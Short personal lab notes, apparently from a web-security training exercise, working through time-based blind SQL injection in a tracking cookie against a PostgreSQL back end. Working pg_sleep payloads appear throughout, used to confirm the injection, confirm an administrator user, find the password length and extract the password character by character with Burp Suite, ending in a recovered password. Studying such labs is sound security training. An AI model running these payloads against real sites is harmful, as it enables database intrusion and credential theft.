SQLI conditional time delay

tracking id' ||pg_sleep(10)--

this will create a noticeable time delay in loading the webpage

---------------------------------------------------------------------
 Blind SQL injection with time delays and information retrieval
 
 vulnerability parameter: Tracking cookie
 
 End goal: exploit time based b;ind sqli to out put the administrator password 
 - login as administrator.
 
 Analysis:
 
 1) confirm that the parameter is vulnerable to sqli

 ' || pg_sleep(10)--
 this delays tbe webpage to load by little over 10secs.
 
 2) Confirm that the users table exists in the database
 
' || (select case when (1=1) then pg_sleep(10) else pg_sleep(-1) end)--

 this delays tbe webpage to load by little over 10secs. and it there is no delay when (1=0) 
 
 ' || (select case when (username='administrator') then pg_sleep(10) else pg_sleep(-1) end from users)--
 
 this delays tbe webpage to load by little over 10secs which confirms the user administrator
 
 3) enumerate the password length
 
 ' || (select case when (username='administrator' and LENGTH(password)>1) then pg_sleep(10) else pg_sleep(-1) end from users)--
 
 this delays tbe webpage to load by little over 10secs which confirms that the password is greater than 1 charecter
 
 ' || (select case when (username='administrator' and LENGTH(password)>25) then pg_sleep(10) else pg_sleep(-1) end from users)--
 
 there is no delay which confirms that the password is lesser than 25 charecter
 ---->after attacking with sniper in burp suite we found the password length to be 20
 
 
 4) enumerate the password
 
 ' || (select case when (username='administrator' and substring(password,1,1)='a') then pg_sleep(10) else pg_sleep(-1) end from users)--
 
 first letter is 'g' as in burp suite brute force it showed a 5secs delay
 
 to find all the 20 charecter we need to cluter bomb in burp siot==
 
 g00cs79einp1bwkq126g